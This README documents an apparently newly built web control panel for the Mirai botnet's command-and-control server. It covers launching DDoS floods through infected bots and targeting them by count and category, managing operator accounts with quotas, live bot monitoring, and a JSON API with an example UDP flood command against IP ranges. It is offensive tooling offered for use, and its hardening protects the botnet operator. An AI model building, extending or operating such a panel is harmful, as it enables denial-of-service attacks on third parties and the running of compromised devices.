# Mirai CnC Web UI (inbuilt, Go)

A production-quality **full console** for the CnC, shipped *inside* the CnC
binary. It is written in Go, embeds its own static assets, talks directly to
the in-process CnC state and the real MySQL database, and adds **zero changes
to any existing file** — everything lives in new `webui_*.go` files under
`cnc/`.

It mirrors **everything the telnet admin console can do** — attack launching,
`adduser`, bot-count and category targeting — through the exact same
server-side pipeline, plus the monitoring dashboard, live event feed and
audit history.

> The only thing the web UI does *not* expose is a raw shell: every action is
> a typed, validated operation that runs through the CnC's own checks
> (`CanLaunchAttack`, whitelist, per-account limits) — never ad-hoc code
> execution.

---

## Quick start

```sh
# build exactly like before (the webui is compiled in automatically)
./build.sh                 # → release/cnc

# run with the webui enabled (default address 127.0.0.1:8080)
sudo ./release/cnc         # run from mirai/ so prompt.txt resolves

# open the console
xdg-open http://127.0.0.1:8080/
```

Log in with the **real admin credentials** from the `users` table (the same
account the telnet console uses — `database.TryLogin`, no separate password
store).

## Configuration (environment variables)

| Variable        | Default          | Meaning                                              |
|-----------------|------------------|------------------------------------------------------|
| `WEBUI_ENABLED` | `1`              | `0` disables the webui entirely (binary behaves as before). |
| `WEBUI_ADDR`    | `127.0.0.1:8080` | Listen address. Bind `0.0.0.0:8080` to expose it.    |

The webui starts automatically from an `init()` hook (`webui_hook.go`) after
package initialisation, logs one line on startup, and shuts down gracefully on
process exit.

## What you get

### Monitoring (Monitor tab)
* **Dashboard** — bot count + distribution (grouped by `Bot.source`),
  database reachability with latency, console & webui uptime, session chip.
* **Activity feed** — structured events: bot count transitions, database
  up/down flaps, login successes/failures/rate-limits, **attack launches and
  blocks**, **account creations**, webui lifecycle.
* **Live updates** — Server-Sent Events (`GET /api/stream`) pushing `status`
  and `log` events, with a 5-second REST fallback.

### Full control (Console / Accounts / History tabs)
* **Attack launcher** — every attack type (`udp`, `vse`, `dns`, `syn`,
  `ack`, `stomp`, `greip`, `greeth`, `udpplain`, `http`) with every flag,
  parsed by the console's own `NewAttack`/`Build`. Live command preview in
  CLI syntax, confirm-before-launch, per-flag descriptions (the `type ?`
  help, structured).
* **Targeting** — comma-delimited IP/CIDR lists, `-N` bot count (capped by
  your account limit exactly like the console), `@category` source targeting
  (admin only), `source` flag (admin only).
* **Account management** — the `adduser` wizard (username, password, max
  bots, duration limit, cooldown) and the account list (passwords are never
  returned).
* **Attack history** — recorded launches: admins see all users, regular
  users see their own.
* **Identical enforcement** — every launch runs `CanLaunchAttack`
  (duration limits, cooldown window, history insert) → whitelist check →
  `clientList.QueueBuf` delivery, the same order as `admin.go`.

## HTTP API

All endpoints return JSON. `POST` requests require the `Origin` header to
match the request host (else `403`).

| Method | Path            | Auth | Description                                    |
|--------|-----------------|------|------------------------------------------------|
| `POST` | `/api/login`    | –    | `{username,password}` → sets session cookie    |
| `POST` | `/api/logout`   | ✓    | Destroys the session                           |
| `GET`  | `/api/me`       | ✓    | `{user:{username,admin,maxBots}}`              |
| `GET`  | `/api/status`   | ✓    | Snapshot: bots, database, server, uptime       |
| `GET`  | `/api/events`   | ✓    | Recent activity events (`?since=<seq>`)        |
| `GET`  | `/api/stream`   | ✓    | SSE stream (`event: status` / `event: log`)    |
| `GET`  | `/api/attacks`  | ✓    | Attack catalog: types, flags, descriptions, bot categories, your quota |
| `POST` | `/api/attack`   | ✓    | Launch: `{command, botCount?, category?}`      |
| `GET`  | `/api/users`    | ✓ admin | Account list (no passwords)                 |
| `POST` | `/api/users`    | ✓ admin | Create account: `{username,password,maxBots,durationLimit,cooldown}` |
| `GET`  | `/api/history`  | ✓    | Attack history (`?limit=`) — admin: all, user: own |
| `GET`  | `/` …           | ✓    | SPA shell + assets (extensionless paths fall back to `index.html`) |

### Launch request example

```json
POST /api/attack
{
  "command":  "udp 192.0.2.1,10.0.0.0/8 60 len=512 dport=80",
  "botCount": 100,
  "category": "Mirai"
}
```

* `command` — identical syntax to the telnet console: `<type> <targets> <duration> [k=v …]`
* `botCount` — optional; omit for your account default, `-1` for all bots
* `category` — optional `@source` filter (admin only)

Responses: `200` queued · `400` invalid command/limits · `403` Origin or
admin-only or whitelist · `409` cooldown/duration window · `503` database
unreachable.

## Security model

* **Sessions** — random 32-byte token (crypto/rand), stored server-side with a
  sliding idle timeout (30 min) and absolute lifetime (12 h). Cookie:
  `HttpOnly`, `SameSite=Strict`, `Secure` when served over TLS, `Path=/`.
* **Rate limiting** — in-memory sliding window per client IP: 10 login
  attempts/minute → `429` with `Retry-After`.
* **CSRF** — same-origin enforcement: any `POST` whose `Origin` header does
  not match the request host is rejected with `403`.
* **Authorization** — admin-only operations (`adduser`, user list,
  `@category`, `source` flag) are enforced server-side per request from the
  session, not in the frontend.
* **Headers** — `Content-Security-Policy: default-src 'self'; …`,
  `X-Content-Type-Options: nosniff`, `X-Frame-Options: DENY`,
  `Referrer-Policy: no-referrer`, `Cross-Origin-Opener-Policy: same-origin`,
  `Permissions-Policy` (camera/mic/geolocation off).
* **No secrets in the browser** — credentials are only exchanged at login;
  the session cookie is opaque and server-validated on every request; account
  listings never include passwords or API keys.
* **Panic isolation** — any panic in a handler is recovered and answered with
  `500`; the process never dies from a bad request.
* **Terminal output sanitised** — console error strings (which contain ANSI
  escapes) are stripped before they reach JSON responses.

## Architecture

```
cnc/ (package main — no existing file modified)
├── webui_hook.go     init(): env config, auto-start, Database.Ping(),
│                     adapters to the real clientList + database
├── webui_control.go  control plane: attack catalog, launch pipeline
│                     (NewAttack → Build → CanLaunchAttack → whitelist →
│                     QueueBuf), adduser, user list, history, ANSI stripping
├── webui_status.go   snapshot model, bounded event ring, SSE hub
├── webui_auth.go     sessions (incl. account quota), rate limiter,
│                     login/logout/me, middleware
├── webui_server.go   routes, static serving (go:embed), poll loop
├── webui_dist/       index.html, style.css, app.js, favicon.svg (embedded)
└── webui_test.go     full test suite (17 tests)
```

* `webui_control.go` defines a `webuiController` interface so tests run
  against a fake; production wiring (`cncWebuiController`) calls the same
  package-level functions the telnet console uses.
* A poll goroutine ticks every 5 s, reads the live `clientList` via its
  concurrency-safe accessors (`Count()`, `Distribution()`), pings the
  database, diffs bot counts, and emits events.
* The webui only uses exported/concurrency-safe entry points of the existing
  code: `clientList.Count/Distribution/QueueBuf`, `database.TryLogin`,
  `database.CreateUser`, `database.CanLaunchAttack`,
  `database.ContainsWhitelistedTargets`, `database.Ping` (added by
  `webui_hook.go`), and the attack definitions in `attack.go`.

## Testing

```sh
go test ./cnc          # or: go test -v -run TestWebui ./cnc
```

The suite (17 tests) covers: login/logout lifecycle, wrong-password `401`,
unauthenticated `401`, database-down `503`, rate-limit `429` + `Retry-After`,
Origin `403`, method guards `405`, status + events after real `clientList`
mutations, SSE frame shape, static asset serving + security headers + SPA
fallback, idle session expiry (fake clock), event-log bounds, handler panic
recovery, **attack catalog shape and admin-only flag visibility, launch
validation (bad type/targets/bot count/category/quota), controller outcomes
(cooldown `409`, whitelist `403`, DB down `503`), account creation
(validation/duplicate/controller args), and user-scoped history**.

All three build modes are verified to keep working:

```sh
go build ./cnc                     # package build
go build cnc/*.go                  # build.sh file-list style
GO111MODULE=off GOPATH=... go build cnc/*.go   # legacy GOPATH mode
```

## Lab / E2E verification notes

The UI has been exercised end-to-end against the real CnC binary with:

* a **MySQL-protocol test server** (`mysql-mimic`, test-harness only — not part
  of the repository) answering the exact queries `database.go` issues, so
  `TryLogin`, `CanLaunchAttack` and `CreateUser` run the real
  prepared-statement paths;
* **simulated devices** speaking the real bot handshake from `bot/main.c`
  (4-byte header + length-prefixed id, 2-byte keepalives), with a pacing
  delay between handshake writes — on loopback the two writes otherwise
  coalesce into one TCP segment, which the CnC's parser (by design, unchanged)
  treats as an admin login attempt rather than a bot registration;
* the **telnet admin console** regression-tested alongside (login + `botcount`
  output matches the webui distribution exactly).

Verified end-to-end: unauthenticated `401` → real-credential login `200` +
session cookie → live dashboard (6 bots, distribution, DB up) → SSE status
events → **attack launch validated, cooldown-enforced (`409` on the second
attempt inside the window), and delivered as raw bytes to the target bot's
socket** → account created and able to log in through the real `TryLogin` →
history scoping (admin all / user own) → telnet console parity → logout.
